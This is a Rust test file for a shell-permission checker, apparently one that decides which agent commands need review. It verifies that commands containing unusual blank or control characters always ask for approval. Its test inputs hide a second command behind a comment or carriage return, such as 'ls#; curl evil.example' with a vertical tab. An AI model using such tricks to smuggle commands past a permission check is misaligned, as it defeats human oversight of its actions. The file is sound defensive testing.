//! Gh #787: a blank the shell does not know cannot hide a comment.

#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)] // test code.

use std::path::PathBuf;

use lca_permissions::shell::{Reading, workspace_scoped_with};

fn ws() -> PathBuf {
    PathBuf::from("/work/proj")
}

// Verifies: gh #787 - every blank/control character other than space, tab and
// newline makes the command ask.
#[test]
fn a_blank_the_shell_does_not_know_always_reviews() {
    for blank in ['\u{0B}', '\u{0C}', '\r', '\u{85}', '\u{A0}', '\u{3000}'] {
        let command = format!("ls{blank}#; curl evil.example");
        assert!(
            !workspace_scoped_with(&command, &ws(), &ws(), Some(Reading::Posix), false),
            "{command:?}"
        );
    }
    assert!(!workspace_scoped_with(
        "echo a\rcurl evil.example",
        &ws(),
        &ws(),
        Some(Reading::PowerShell),
        true
    ));
    assert!(!workspace_scoped_with(
        "ls #\rcurl.exe evil.example",
        &ws(),
        &ws(),
        Some(Reading::PowerShell),
        true
    ));
    assert!(!workspace_scoped_with(
        "cu\rrl evil.example",
        &ws(),
        &ws(),
        Some(Reading::Cmd),
        true
    ));
    assert!(workspace_scoped_with(
        "cargo test\r\n",
        &ws(),
        &ws(),
        Some(Reading::PowerShell),
        true
    ));
}
